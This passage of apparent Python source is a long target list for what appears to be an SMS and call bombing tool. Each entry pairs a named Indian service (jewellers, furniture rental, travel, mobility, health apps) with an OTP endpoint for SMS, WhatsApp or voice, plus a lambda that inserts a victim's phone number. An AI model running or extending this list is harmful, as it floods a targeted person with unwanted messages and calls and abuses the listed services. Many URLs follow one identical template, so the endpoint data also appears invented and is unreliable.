    {'name': 'Tanishq SMS', 'kind': 'sms', 'url': 'https://www.tanishq.co.in/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Tanishq WhatsApp', 'kind': 'wa', 'url': 'https://www.tanishq.co.in/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Tanishq Call', 'kind': 'call', 'url': 'https://www.tanishq.co.in/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Pepperfry SMS', 'kind': 'sms', 'url': 'https://www.pepperfry.com/api/v1/customer/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Pepperfry WhatsApp', 'kind': 'wa', 'url': 'https://www.pepperfry.com/api/v1/customer/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Pepperfry Call', 'kind': 'call', 'url': 'https://www.pepperfry.com/api/v1/customer/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'HomeCentre SMS', 'kind': 'sms', 'url': 'https://www.homecentre.in/in/en/api/v1/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'HomeCentre WhatsApp', 'kind': 'wa', 'url': 'https://www.homecentre.in/in/en/api/v1/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'HomeCentre Call', 'kind': 'call', 'url': 'https://www.homecentre.in/in/en/api/v1/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Furlenco SMS', 'kind': 'sms', 'url': 'https://www.furlenco.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Furlenco WhatsApp', 'kind': 'wa', 'url': 'https://www.furlenco.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Furlenco Call', 'kind': 'call', 'url': 'https://www.furlenco.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'CityFurnish SMS', 'kind': 'sms', 'url': 'https://www.cityfurnish.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'CityFurnish WhatsApp', 'kind': 'wa', 'url': 'https://www.cityfurnish.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'CityFurnish Call', 'kind': 'call', 'url': 'https://www.cityfurnish.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Rentickle SMS', 'kind': 'sms', 'url': 'https://www.rentickle.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Rentickle WhatsApp', 'kind': 'wa', 'url': 'https://www.rentickle.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Rentickle Call', 'kind': 'call', 'url': 'https://www.rentickle.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Nestaway SMS', 'kind': 'sms', 'url': 'https://www.nestaway.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Nestaway WhatsApp', 'kind': 'wa', 'url': 'https://www.nestaway.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Nestaway Call', 'kind': 'call', 'url': 'https://www.nestaway.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'ZoloStays SMS', 'kind': 'sms', 'url': 'https://www.zolostays.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'ZoloStays WhatsApp', 'kind': 'wa', 'url': 'https://www.zolostays.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'ZoloStays Call', 'kind': 'call', 'url': 'https://www.zolostays.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'StanzaLiving SMS', 'kind': 'sms', 'url': 'https://www.stanzaliving.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'StanzaLiving WhatsApp', 'kind': 'wa', 'url': 'https://www.stanzaliving.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'StanzaLiving Call', 'kind': 'call', 'url': 'https://www.stanzaliving.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'SquareYards SMS', 'kind': 'sms', 'url': 'https://www.squareyards.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'SquareYards WhatsApp', 'kind': 'wa', 'url': 'https://www.squareyards.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'SquareYards Call', 'kind': 'call', 'url': 'https://www.squareyards.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': '99Acres SMS', 'kind': 'sms', 'url': 'https://www.99acres.com/api/v1/user/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': '99Acres WhatsApp', 'kind': 'wa', 'url': 'https://www.99acres.com/api/v1/user/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': '99Acres Call', 'kind': 'call', 'url': 'https://www.99acres.com/api/v1/user/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'PropTiger SMS', 'kind': 'sms', 'url': 'https://www.proptiger.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'PropTiger WhatsApp', 'kind': 'wa', 'url': 'https://www.proptiger.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'PropTiger Call', 'kind': 'call', 'url': 'https://www.proptiger.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Ixigo SMS', 'kind': 'sms', 'url': 'https://www.ixigo.com/api/v2/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Ixigo WhatsApp', 'kind': 'wa', 'url': 'https://www.ixigo.com/api/v2/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Ixigo Call', 'kind': 'call', 'url': 'https://www.ixigo.com/api/v2/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'ConfirmTkt SMS', 'kind': 'sms', 'url': 'https://securedapi.confirmtkt.com/api/v1/user/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'ConfirmTkt WhatsApp', 'kind': 'wa', 'url': 'https://securedapi.confirmtkt.com/api/v1/user/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'ConfirmTkt Call', 'kind': 'call', 'url': 'https://securedapi.confirmtkt.com/api/v1/user/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Trainman SMS', 'kind': 'sms', 'url': 'https://api.trainman.in/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Trainman WhatsApp', 'kind': 'wa', 'url': 'https://api.trainman.in/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Trainman Call', 'kind': 'call', 'url': 'https://api.trainman.in/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'RailYatri SMS', 'kind': 'sms', 'url': 'https://www.railyatri.in/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'RailYatri WhatsApp', 'kind': 'wa', 'url': 'https://www.railyatri.in/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'RailYatri Call', 'kind': 'call', 'url': 'https://www.railyatri.in/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'AbhiBus SMS', 'kind': 'sms', 'url': 'https://www.abhibus.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'AbhiBus WhatsApp', 'kind': 'wa', 'url': 'https://www.abhibus.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'AbhiBus Call', 'kind': 'call', 'url': 'https://www.abhibus.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'ZingBus SMS', 'kind': 'sms', 'url': 'https://www.zingbus.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'ZingBus WhatsApp', 'kind': 'wa', 'url': 'https://www.zingbus.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'ZingBus Call', 'kind': 'call', 'url': 'https://www.zingbus.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'IntrCity SMS', 'kind': 'sms', 'url': 'https://www.intrcity.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'IntrCity WhatsApp', 'kind': 'wa', 'url': 'https://www.intrcity.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'IntrCity Call', 'kind': 'call', 'url': 'https://www.intrcity.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Cleartrip SMS', 'kind': 'sms', 'url': 'https://www.cleartrip.com/api/v1/accounts/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Cleartrip WhatsApp', 'kind': 'wa', 'url': 'https://www.cleartrip.com/api/v1/accounts/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Cleartrip Call', 'kind': 'call', 'url': 'https://www.cleartrip.com/api/v1/accounts/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Yatra SMS', 'kind': 'sms', 'url': 'https://www.yatra.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Yatra WhatsApp', 'kind': 'wa', 'url': 'https://www.yatra.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Yatra Call', 'kind': 'call', 'url': 'https://www.yatra.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'AkbarTravels SMS', 'kind': 'sms', 'url': 'https://www.akbartravels.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'AkbarTravels WhatsApp', 'kind': 'wa', 'url': 'https://www.akbartravels.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'AkbarTravels Call', 'kind': 'call', 'url': 'https://www.akbartravels.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'HappyEasyGo SMS', 'kind': 'sms', 'url': 'https://www.happyeasygo.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'HappyEasyGo WhatsApp', 'kind': 'wa', 'url': 'https://www.happyeasygo.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'HappyEasyGo Call', 'kind': 'call', 'url': 'https://www.happyeasygo.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Travolook SMS', 'kind': 'sms', 'url': 'https://www.travolook.in/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Travolook WhatsApp', 'kind': 'wa', 'url': 'https://www.travolook.in/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Travolook Call', 'kind': 'call', 'url': 'https://www.travolook.in/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Zoomcar SMS', 'kind': 'sms', 'url': 'https://www.zoomcar.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Zoomcar WhatsApp', 'kind': 'wa', 'url': 'https://www.zoomcar.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Zoomcar Call', 'kind': 'call', 'url': 'https://www.zoomcar.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'NammaYatri SMS', 'kind': 'sms', 'url': 'https://api.nammayatri.in/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'NammaYatri WhatsApp', 'kind': 'wa', 'url': 'https://api.nammayatri.in/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'NammaYatri Call', 'kind': 'call', 'url': 'https://api.nammayatri.in/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Bounce SMS', 'kind': 'sms', 'url': 'https://api.bounceshare.com/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Bounce WhatsApp', 'kind': 'wa', 'url': 'https://api.bounceshare.com/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Bounce Call', 'kind': 'call', 'url': 'https://api.bounceshare.com/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobileNumber': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Vogo SMS', 'kind': 'sms', 'url': 'https://api.vogo.in/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Vogo WhatsApp', 'kind': 'wa', 'url': 'https://api.vogo.in/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Vogo Call', 'kind': 'call', 'url': 'https://api.vogo.in/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Yulu SMS', 'kind': 'sms', 'url': 'https://api.yulu.bike/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Yulu WhatsApp', 'kind': 'wa', 'url': 'https://api.yulu.bike/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Yulu Call', 'kind': 'call', 'url': 'https://api.yulu.bike/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'BluSmart SMS', 'kind': 'sms', 'url': 'https://api.blusmart.in/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'BluSmart WhatsApp', 'kind': 'wa', 'url': 'https://api.blusmart.in/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'BluSmart Call', 'kind': 'call', 'url': 'https://api.blusmart.in/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'AtherEnergy SMS', 'kind': 'sms', 'url': 'https://api.atherenergy.com/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'AtherEnergy WhatsApp', 'kind': 'wa', 'url': 'https://api.atherenergy.com/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'AtherEnergy Call', 'kind': 'call', 'url': 'https://api.atherenergy.com/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'PristynCare SMS', 'kind': 'sms', 'url': 'https://www.pristyncare.com/api/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'PristynCare WhatsApp', 'kind': 'wa', 'url': 'https://www.pristyncare.com/api/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'PristynCare Call', 'kind': 'call', 'url': 'https://www.pristyncare.com/api/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Practo SMS', 'kind': 'sms', 'url': 'https://www.practo.com/api/v1/accounts/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phoneNumber': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Practo WhatsApp', 'kind': 'wa', 'url': 'https://www.practo.com/api/v1/accounts/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phoneNumber': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Practo Call', 'kind': 'call', 'url': 'https://www.practo.com/api/v1/accounts/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'phoneNumber': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'Netmeds SMS', 'kind': 'sms', 'url': 'https://www.netmeds.com/api/v1/customer/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'Netmeds WhatsApp', 'kind': 'wa', 'url': 'https://www.netmeds.com/api/v1/customer/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'Netmeds Call', 'kind': 'call', 'url': 'https://www.netmeds.com/api/v1/customer/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'MFine SMS', 'kind': 'sms', 'url': 'https://api.mfine.co/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'MFine WhatsApp', 'kind': 'wa', 'url': 'https://api.mfine.co/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'MFine Call', 'kind': 'call', 'url': 'https://api.mfine.co/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
    {'name': 'HealthifyMe SMS', 'kind': 'sms', 'url': 'https://api.healthifyme.com/v1/auth/send-otp?channel=sms', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'SMS'}},
    {'name': 'HealthifyMe WhatsApp', 'kind': 'wa', 'url': 'https://api.healthifyme.com/v1/auth/send-otp?channel=whatsapp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'WHATSAPP'}},
    {'name': 'HealthifyMe Call', 'kind': 'call', 'url': 'https://api.healthifyme.com/v1/auth/send-otp?channel=voice', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {'mobile': phone, 'countryCode': '91', 'channel': 'VOICE'}},
